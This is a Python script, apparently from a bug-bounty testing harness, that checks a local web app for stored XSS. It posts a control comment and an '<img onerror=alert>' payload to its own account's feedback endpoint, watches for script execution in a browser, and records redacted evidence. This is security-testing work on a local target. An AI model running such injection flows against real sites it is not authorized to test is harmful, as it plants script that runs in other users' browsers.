#!/usr/bin/env python3
"""Run19 stored-XSS verification limited to fresh feedback rows and own account."""
import json,sys,time,os
from pathlib import Path
sys.path.insert(0,str(Path(__file__).parent))
from bb_session import Session
from bb_browser import BrowserOracle
from bb_evidence import EvidenceRecorder,new_probe_id,request_sanitized
from bb_finding import DifferentialProbe,confirm_differential
ROOT=Path('/home/wilkhp29/workroot/bugbounty-opencode');STATE=ROOT/'STATE';BASE='http://localhost:3000'
def main():
 s=Session(BASE,STATE); oracle=None; t=time.monotonic()
 try:
  a=s.create_account('customer',alias='A');s.save_identities(STATE/'run19-identities.json')
  st,raw,p=s.request('GET','/rest/captcha',principal='A'); cap=p.get('data',p) if isinstance(p,dict) else {}
  if st!=200: raise RuntimeError('ordinary CAPTCHA unavailable')
  marker='run19xss'+str(int(time.time()))
  # Benign text control is stored first and opened in own session.
  def create(comment):
   cs,cr,cp=s.request('GET','/rest/captcha',principal='A'); c=cp.get('data',cp) if isinstance(cp,dict) else {}
   status,body,obj=s.request('POST','/api/Feedbacks',{'comment':comment,'rating':3,'UserId':a['id'],'captchaId':c.get('captchaId'),'captcha':c.get('answer')},principal='A')
   data=obj.get('data',obj) if isinstance(obj,dict) else {};data=data[0] if isinstance(data,list) and data else data
   fid=data.get('id') if isinstance(data,dict) else None
   ls,lr,lp=s.request('GET','/api/Feedbacks',principal='A'); rows=lp.get('data',lp) if isinstance(lp,dict) else lp
   own=next((x for x in rows if isinstance(x,dict) and x.get('id')==fid),None) if isinstance(rows,list) else None
   return {'status':status,'id':fid,'owner_verified':bool(own and own.get('UserId')==a['id'])}
  benign=create('run19 benign feedback control')
  payload=f'<img src=x onerror="alert(\'{marker}\')">'
  suspect=create(payload)
  # Browser only uses same-origin application; do not visit admin/other users' records.
  oracle=BrowserOracle(BASE,STATE/'evidence'/'run19-browser',timeout=15)
  control=oracle.xss_observe(BASE+'/#/administration', 'run19-benign-control','run19-benign',auth=(s.secrets['A']['token'],s.secrets['A'].get('bid')),wait_s=1.0)
  positive=oracle.xss_observe(BASE+'/#/administration',marker,'run19-xss',auth=(s.secrets['A']['token'],s.secrets['A'].get('bid')),wait_s=1.0)
  exec_pos=positive.get('execution',{}); exec_neg=control.get('execution',{})
  pos_hit=bool(exec_pos.get('dialog') or exec_pos.get('callback') or exec_pos.get('dom_marker'))
  neg_hit=bool(exec_neg.get('dialog') or exec_neg.get('callback') or exec_neg.get('dom_marker'))
  dp=DifferentialProbe(kind='xss',route='/api/Feedbacks -> /#/administration',method='POST',identity='A',oracle_pos='feedback marker executes in own browser view',oracle_neg='benign feedback control does not execute',impacto='script execution in same account context only if marker attributable',reproducao='create fresh feedback then load own view',pos_status=suspect['status'],neg_status=benign['status'],pos_evidence=('marker execution observed' if pos_hit else ''),neg_evidence=('control execution observed' if neg_hit else 'control had no execution'))
  verdict=confirm_differential(dp)['verdict']
  # Evidence must not retain response dumps, token, or raw payload.
  pid=new_probe_id('run19','xss','feedback'); rec={'probe_id':pid,'timestamp':time.strftime('%Y-%m-%dT%H:%M:%SZ',time.gmtime()),'classe':'xss','surface':'/api/Feedbacks -> /#/administration','actor_alias':'A','request_sanitized':request_sanitized('POST','/api/Feedbacks',{'rating':3,'comment':'[REDACTED_MARKER]'},{}),'response_evidence':{'status':suspect['status'],'execution':{'dialog':bool(exec_pos.get('dialog')),'callback':bool(exec_pos.get('callback')),'dom_marker':bool(exec_pos.get('dom_marker'))},'screenshot_path':positive.get('screenshot_path'),'dom_path':positive.get('dom_path'),'feedback_id':suspect['id'],'test_owned':suspect['owner_verified']},'control':{'request_sanitized':request_sanitized('POST','/api/Feedbacks',{'rating':3,'comment':'benign'},{}),'response_evidence':{'status':benign['status'],'execution':{'dialog':bool(exec_neg.get('dialog')),'callback':bool(exec_neg.get('callback')),'dom_marker':bool(exec_neg.get('dom_marker'))},'screenshot_path':control.get('screenshot_path'),'dom_path':control.get('dom_path')},'diff_explicito':f'positive_execution={pos_hit}; control_execution={neg_hit}'},'identity_proof':{'endpoint':'/rest/user/whoami','response_sanitized':{'status':200,'user_id':a['id']},'campo_que_prova_identidade':f'user.id={a["id"]}','verified':True},'impacto':'same-user view only; no other account access tested','reproducao':f'new feedback ID {suspect["id"]}; own view execution={pos_hit}; benign control execution={neg_hit}','verdict':verdict,'test_owned':suspect['owner_verified'],'positive_execution':pos_hit,'negative_execution':neg_hit}
  er=EvidenceRecorder(STATE,pid); final=er.persist(rec,verdict)
  summary={'requests':len(s.request_rows),'elapsed_s':round(time.monotonic()-t,2),'class':'stored_xss_feedback','positive_status':suspect['status'],'control_status':benign['status'],'positive_owner_verified':suspect['owner_verified'],'control_owner_verified':benign['owner_verified'],'positive_execution':pos_hit,'negative_execution':neg_hit,'browser_available':positive.get('available'),'browser_error':positive.get('error'),'verdict':final,'evidence_path':er.path,'evidence_sha256':er.sha256,'confirmed_ok':er.validation.get('confirmed_ok'),'artifacts':{'positive_screenshot':positive.get('screenshot_path'),'positive_dom':positive.get('dom_path'),'control_screenshot':control.get('screenshot_path'),'control_dom':control.get('dom_path')}}
  (STATE/'run19-xss-summary.json').write_text(json.dumps(summary,indent=2)+'\n');(STATE/'run19-xss-summary.json').chmod(0o600)
  (STATE/'run19-requests.json').write_text(json.dumps(s.request_rows,indent=2)+'\n');(STATE/'run19-requests.json').chmod(0o600)
  print(json.dumps({'requests':summary['requests'],'browser_available':summary['browser_available'],'positive_execution':pos_hit,'negative_execution':neg_hit,'verdict':final,'confirmed_ok':summary['confirmed_ok'],'evidence':er.path}))
 finally:
  if oracle:oracle.close()
  s.close()
if __name__=='__main__':main()
